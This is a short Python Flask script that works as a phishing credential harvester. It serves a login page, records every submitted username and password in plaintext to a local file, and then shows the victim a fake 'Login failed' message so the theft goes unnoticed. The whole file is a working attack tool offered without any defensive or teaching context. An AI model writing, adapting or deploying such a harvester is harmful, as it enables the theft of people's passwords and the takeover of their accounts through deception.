from flask import Flask, request, send_file

app = Flask(__name__)

@app.route('/')
def index():
    return send_file('login.html')

@app.route('/capture', methods=['POST'])
def capture():
    username = request.form.get('username')
    password = request.form.get('password')
    with open('creds.txt', 'a') as f:
        f.write(f'Username: {username} | Password: {password}\n')
    return '<h3>Login failed, please try again.</h3>'

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8888)